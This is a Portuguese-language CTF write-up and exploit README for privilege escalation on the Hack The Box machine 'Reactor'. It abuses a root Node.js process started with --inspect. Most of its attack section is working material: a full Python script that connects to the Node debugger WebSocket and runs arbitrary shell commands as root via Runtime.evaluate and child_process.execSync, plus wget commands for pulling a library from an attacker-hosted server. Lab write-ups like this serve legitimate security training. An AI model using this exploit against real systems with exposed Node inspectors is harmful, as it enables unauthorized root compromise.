# Reactor-HTB-PrivEscal
## Visão Geral
Após obter uma shell como o usuário engineer na máquina Reactor (Hack The Box), o próximo passo é analisar processos executados com privilégios elevados.
Durante a enumeração, identificamos um processo interessante rodando como root:

```engineer@reactor:~$ ps aux | grep "root"```

Entre os resultados, destacamos:

```root  2069  0.0  1.1 1066280 46888 ?  Ssl  16:42  0:00 /usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js```

Esse processo é um runtime Node.js iniciado com o parâmetro:

```--inspect=127.0.0.1:9229```

Esse argumento ativa o debugger remoto do Node.js, limitado ao localhost.
Isso significa que existe um serviço de depuração acessível internamente, que permite interação via protocolo WebSocket.
Para confirmar a URL ativa do debugger:

```engineer@reactor:~$ curl -s http://127.0.0.1:9229/json/list | grep webSocketDebuggerUrl```

Exemplo de retorno:
```"webSocketDebuggerUrl": "ws://127.0.0.1:9229/af89b2f4-b9eb-4196-9fc0-0000f46fe3e3"```
> Atenção: Este é a URL que você deve colocar no exploit na variavél 'uri' para funcionar.
## Exploração

O exploit utiliza a API de debugging do Node.js para executar código JavaScript dentro do contexto do processo root.
Isso é possível através da função:
```Runtime.evaluate```

Que permite avaliar expressões diretamente no runtime do processo.
A exploração consiste em injetar comandos via:

```process.mainModule.require('child_process').execSync('<comando>')```

## Requisitos

A dependência necessária é:

```websockets```

Se não for possível instalar via pip na máquina alvo, pode-se transferir a biblioteca manualmente.

## Instalação da dependência (caso necessário)

### Na máquina atacante (host):

```pip install websockets```

Depois, hospede a biblioteca:

```python3 -m http.server <PORTA>```

### Na máquina alvo:

```
cd /home/engineer
wget -r http://<SEU-IP>:<PORTA>/websockets
```
Isso transfere o módulo necessário para execução do exploit.

## Execução do exploit

Crie o arquivo:
```engineer@reactor:~$ nano privescal.py```

Dê permissão de execução:

```chmod +x privescal.py```

## Código do exploit
```
import asyncio
import websockets
import json

async def conectar_websocket():
    uri = "ws://127.0.0.1:9229/9b230c4b-ab70-491e-9eef-1ed133a08467"

    try:
        async with websockets.connect(uri) as websocket:
            print("[i] Conectado com sucesso ao target!")

            while True:
                command = input("> ")

                if command == "exit":
                    break

                cmd = f"process.mainModule.require('child_process').execSync('{command}').toString()"

                request = {
                    "id": 1,
                    "method": "Runtime.evaluate",
                    "params": {
                        "expression": cmd
                    }
                }

                await websocket.send(json.dumps(request))
                print(f"[i] Enviado {request}")

                resposta = await websocket.recv()
                msg = json.loads(resposta)

                output = msg["result"]["result"]["value"]
                print(output.strip())

    except Exception as e:
        print(f"Erro ao conectar ou comunicar: {e}")

asyncio.run(conectar_websocket())
```
## Uso
Execute o script:

```python3 privescal.py ```
Depois, insira comandos normalmente no prompt interativo.
Para encerrar:
```exit```

## Disclaimer !

Este projeto foi desenvolvido exclusivamente para fins educacionais e de pesquisa em segurança ofensiva em ambientes controlados, como laboratórios (ex: Hack The Box).
Qualquer uso fora de ambientes autorizados pode ser ilegal e é de inteira responsabilidade do executor.
O autor não se responsabiliza por uso indevido desta técnica.
